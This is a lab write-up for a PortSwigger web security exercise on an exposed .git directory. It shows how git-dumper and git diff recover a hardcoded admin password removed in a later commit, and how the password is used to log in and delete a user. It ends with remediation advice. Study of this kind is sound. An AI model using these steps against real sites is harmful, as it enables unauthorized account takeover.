# Lab: Information Disclosure in Version Control History

**Category:** Information Disclosure
**Difficulty:** Practitioner
**Lab link:** [Information disclosure in version control history](https://portswigger.net/web-security/information-disclosure/exploiting/lab-infoleak-in-version-control-history)

## Overview

The `.git` directory is exposed on the web server. Downloading the repository history reveals a commit that removed a hardcoded admin password from a config file. The password can be recovered from the diff and used to log in as administrator.

## Key Concepts

- **Exposed .git directory:** If the `.git` folder is served by the web server, the entire repository history is downloadable — including files and content that were deleted in later commits.
- **Git history is permanent:** Removing a secret in a commit does not erase it. The old value lives forever in the commit history and is recoverable with `git diff` or `git show`.
- **git-dumper:** A tool that reconstructs a git repository from an exposed `.git` directory by crawling and fetching all object files.

## Attack Flow

### Step 1 — Confirm the exposed .git directory

Navigate to `/.git/` — if directory listing is enabled or git-dumper can enumerate objects, the repo is downloadable.

### Step 2 — Dump the repository

```bash
git-dumper https://LAB-ID.web-security-academy.net/.git/ ./dumped-repo
```

### Step 3 — Read the commit history

```bash
cd dumped-repo
git log --oneline
```

Output:
```
a6d346f Remove admin password from config
d4210d2 Add skeleton admin panel
```

### Step 4 — Extract the removed password

```bash
git diff HEAD~1 HEAD
```

Output:
```diff
-ADMIN_PASSWORD=8krlcvc3a0u8ja2oy3eo
+ADMIN_PASSWORD=env('ADMIN_PASSWORD')
```

### Step 5 — Log in as administrator and delete carlos

Use the recovered password at `/login`:
- Username: `administrator`
- Password: `8krlcvc3a0u8ja2oy3eo`

Navigate to `/admin` and delete carlos.

## Remediation

- Never commit secrets to version control — not even temporarily.
- If a secret is ever committed, rotate it immediately; removing it in a later commit does not help.
- Block access to `.git` at the web server level (deny all requests to `/.git/`).
- Use a secrets scanner in CI (e.g. `truffleHog`, `gitleaks`) to catch accidental commits before they reach remote.
